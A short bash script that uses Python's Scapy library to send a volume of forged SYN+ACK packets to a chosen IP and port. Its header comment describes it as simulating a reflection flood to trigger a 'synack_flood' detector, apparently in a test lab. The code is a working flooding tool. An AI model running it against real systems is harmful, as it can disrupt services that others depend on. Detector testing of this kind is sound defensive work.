#!/bin/bash
# SYN+ACK reflection flood — triggers synack_flood detector
# Sends high volume SYN+ACK to a victim (simulating reflected amplification)
TARGET="${1:-172.28.0.20}"
PORT="${2:-80}"
COUNT="${3:-500}"
python3 -c "
from scapy.all import *
pkts = [IP(dst='$TARGET')/TCP(sport=RandShort(), dport=$PORT, flags='SA') for _ in range($COUNT)]
send(pkts, verbose=False)
"
